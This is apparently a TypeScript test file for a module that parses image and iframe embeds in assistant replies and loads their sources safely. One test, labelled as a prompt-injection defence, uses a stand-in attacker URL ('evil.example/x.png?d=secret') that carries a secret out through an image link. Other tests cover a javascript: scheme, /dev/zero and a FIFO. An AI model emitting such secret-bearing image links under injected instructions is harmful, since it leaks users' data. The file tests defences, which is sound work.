/**
 * Replies may hold `<img>` / `<iframe>` lines and ```svg fences. The parser
 * finds them; the splitter cuts a reply into markdown and figure segments.
 * Anything inside code, indented code or prose stays markdown.
 */
import { execFileSync } from "node:child_process";
import { closeSync, constants, mkdtempSync, openSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it, vi } from "vitest";
import { embedLink, fetchSource, MAX_SOURCE_BYTES, parseEmbed } from "../omp-lib/graphic-render/embed.ts";
import { holdPartialEmbed, splitReply } from "../omp-lib/graphic-render/segments.ts";

describe("parseEmbed", () => {
	it("reads an img with alt", () => {
		expect(parseEmbed('<img src="a.png" alt="A chart">')).toEqual({ kind: "img", src: "a.png", label: "A chart" });
	});

	it("reads an iframe with title and px size", () => {
		expect(parseEmbed('<iframe src="x.html" title="T" width="400" height="200px"></iframe>')).toEqual({
			kind: "iframe",
			src: "x.html",
			label: "T",
			size: { w: 400, h: 200 },
		});
	});

	it("ignores a size that is not px", () => {
		expect(parseEmbed('<iframe src="x.html" width="60%"></iframe>')?.size).toBeUndefined();
	});

	it("accepts single quotes, bare values and a self-closing img", () => {
		expect(parseEmbed("<img src='a b.png' alt=pic />")).toEqual({ kind: "img", src: "a b.png", label: "pic" });
	});

	it("decodes entities in attributes", () => {
		expect(parseEmbed('<img src="p.png?x=1&amp;y=2">')?.src).toBe("p.png?x=1&y=2");
	});

	it("rejects a tag without src", () => {
		expect(parseEmbed('<img alt="x">')).toBeUndefined();
	});

	it("rejects a tag with text around it", () => {
		expect(parseEmbed('see <img src="a.png">')).toBeUndefined();
		expect(parseEmbed('<iframe src="a.html"></iframe> more')).toBeUndefined();
	});
});

describe("embedLink", () => {
	it("keeps an http(s) URL", () => {
		expect(embedLink("https://example.com/a?b=1", "/w")).toEqual({ url: "https://example.com/a?b=1" });
	});

	it("resolves a relative path against cwd and drops the query from the file", () => {
		expect(embedLink("site/page.html?tab=2#top", "/w")).toEqual({
			file: "/w/site/page.html",
			url: "file:///w/site/page.html?tab=2#top",
		});
	});

	it("keeps an absolute path", () => {
		expect(embedLink("/tmp/a.png", "/w")).toEqual({ file: "/tmp/a.png", url: "file:///tmp/a.png" });
	});

	it("reads a file: URL", () => {
		expect(embedLink("file:///tmp/a%20b.png", "/w")).toEqual({ file: "/tmp/a b.png", url: "file:///tmp/a%20b.png" });
	});

	it("has no link for data: and unknown schemes", () => {
		expect(embedLink("data:image/png;base64,AAAA", "/w")).toBeUndefined();
		expect(embedLink("javascript:alert(1)", "/w")).toBeUndefined();
	});
});

describe("fetchSource", () => {
	const signal = new AbortController().signal;

	// The image type comes from the bytes (sniffImageMime), never from the src.
	it("decodes a base64 data: URI to its bytes only", async () => {
		const got = await fetchSource("data:image/png;base64,aGk=", "/w", signal);
		expect(Object.keys(got)).toEqual(["bytes"]);
		expect(Buffer.from(got.bytes).toString()).toBe("hi");
	});

	it("decodes a percent-encoded data: URI", async () => {
		const got = await fetchSource("data:image/svg+xml,%3Csvg%3E", "/w", signal);
		expect(Buffer.from(got.bytes).toString()).toBe("<svg>");
	});

	it("reads a local file relative to cwd", async () => {
		const dir = mkdtempSync(join(tmpdir(), "gr-"));
		writeFileSync(join(dir, "a.txt"), "local");
		const got = await fetchSource("a.txt", dir, signal);
		expect(Buffer.from(got.bytes).toString()).toBe("local");
	});

	it("rejects an unknown scheme", async () => {
		await expect(fetchSource("javascript:x", "/w", signal)).rejects.toThrow();
	});

	// GR1: a prompt injection can put a secret in an image URL; pi must not fetch it.
	it.each(["https://evil.example/x.png?d=secret", "http://127.0.0.1/x.png"])("does not fetch a web address: %s", async (src) => {
		const spy = vi.spyOn(globalThis, "fetch");
		await expect(fetchSource(src, "/w", signal)).rejects.toThrow("remote images are off");
		expect(spy).not.toHaveBeenCalled();
		spy.mockRestore();
	});

	it("allows 20 MB", () => {
		expect(MAX_SOURCE_BYTES).toBe(20 * 1024 * 1024);
	});

	// GR3: /dev/zero filled 871 MB in 1.5 s.
	it.each(["/dev/zero", tmpdir()])("refuses %s (not a regular file)", async (path) => {
		await expect(fetchSource(path, "/w", signal)).rejects.toThrow("not a regular file");
	});

	it("refuses a file over the limit and keeps one at the limit", async () => {
		const dir = mkdtempSync(join(tmpdir(), "gr-"));
		writeFileSync(join(dir, "ten"), "0123456789");
		writeFileSync(join(dir, "eleven"), "0123456789A");
		expect((await fetchSource("ten", dir, signal, 10)).bytes.length).toBe(10);
		await expect(fetchSource("eleven", dir, signal, 10)).rejects.toThrow("larger than");
	});

	it("refuses a data: URI over the limit", async () => {
		expect((await fetchSource("data:image/png;base64,aGk=", "/w", signal, 2)).bytes.length).toBe(2);
		await expect(fetchSource("data:image/png;base64,aGlp", "/w", signal, 2)).rejects.toThrow("larger than");
		await expect(fetchSource("data:,abc", "/w", signal, 2)).rejects.toThrow("larger than");
	});

	// F87: open() on a FIFO waits for a writer and the timeout cannot stop it.
	it("refuses a FIFO at once, without a wait for a writer", async () => {
		const fifo = join(mkdtempSync(join(tmpdir(), "gr-fifo-")), "pipe.png");
		execFileSync("mkfifo", [fifo]);
		try {
			const result = await Promise.race([
				fetchSource(fifo, "/", AbortSignal.timeout(5000)).then(
					() => "loaded",
					(error: Error) => error.message,
				),
				new Promise((r) => setTimeout(() => r("still waiting"), 500)),
			]);
			expect(result).toBe("not a regular file");
		} finally {
			// A writer frees an open() that is still blocked, so the worker can exit.
			try {
				closeSync(openSync(fifo, constants.O_WRONLY | constants.O_NONBLOCK));
			} catch {}
		}
	});

	it("stops when the signal is already aborted", async () => {
		const dir = mkdtempSync(join(tmpdir(), "gr-"));
		writeFileSync(join(dir, "a"), "x");
		await expect(fetchSource("a", dir, AbortSignal.abort())).rejects.toThrow();
	});
});

const ON = { embeds: true };

describe("splitReply", () => {
	it("keeps plain text as one markdown segment", () => {
		expect(splitReply("hello\n\nworld", ON)).toEqual([{ kind: "md", text: "hello\n\nworld" }]);
	});

	it("lifts an embed line out of the text", () => {
		const text = 'Here it is:\n\n<iframe src="a.html" title="A"></iframe>\n\nDone.';
		expect(splitReply(text, ON)).toEqual([
			{ kind: "md", text: "Here it is:" },
			{ kind: "embed", embed: { kind: "iframe", src: "a.html", label: "A" } },
			{ kind: "md", text: "Done." },
		]);
	});

	it("lifts an embed line that sits inside a paragraph", () => {
		expect(splitReply('Look:\n<img src="a.png">\nnice', ON)).toEqual([
			{ kind: "md", text: "Look:" },
			{ kind: "embed", embed: { kind: "img", src: "a.png", label: "" } },
			{ kind: "md", text: "nice" },
		]);
	});

	it("leaves an embed inside a code fence as markdown", () => {
		const text = '```html\n<img src="a.png">\n```';
		expect(splitReply(text, ON)).toEqual([{ kind: "md", text }]);
	});

	it("leaves an indented embed (code block) and inline code as markdown", () => {
		const text = '    <img src="a.png">\n\nuse `<img src="a.png">` here';
		expect(splitReply(text, ON)).toEqual([{ kind: "md", text }]);
	});

	it("leaves a closed svg fence as markdown", () => {
		const text = 'Fig:\n\n```svg\n<svg viewBox="0 0 10 10"></svg>\n```\n\nend';
		expect(splitReply(text, ON)).toEqual([{ kind: "md", text }]);
	});

	it("ends a tilde fence only at a closer as long as its opener", () => {
		const text = '~~~~html\n<img src="a.png">\n~~~\n<img src="b.png">\n~~~~\n<img src="c.png">';
		expect(splitReply(text, ON)).toEqual([
			{ kind: "md", text: '~~~~html\n<img src="a.png">\n~~~\n<img src="b.png">\n~~~~' },
			{ kind: "embed", embed: { kind: "img", src: "c.png", label: "" } },
		]);
	});

	it("leaves an unclosed fence as markdown (still streaming)", () => {
		const text = '```html\n<img src="a.png">';
		expect(splitReply(text, ON)).toEqual([{ kind: "md", text }]);
	});

	it("does nothing when a kind is off", () => {
		const text = '<img src="a.png">';
		expect(splitReply(text, { embeds: false })).toEqual([{ kind: "md", text }]);
	});
});

describe("holdPartialEmbed", () => {
	it("hides an embed tag that is still being written on the last line", () => {
		expect(holdPartialEmbed('Text\n<iframe src="a.ht')).toBe("Text\n");
	});

	it("keeps a complete tag and normal text", () => {
		expect(holdPartialEmbed('Text\n<img src="a.png">')).toBe('Text\n<img src="a.png">');
		expect(holdPartialEmbed("Text\nmore")).toBe("Text\nmore");
	});
});
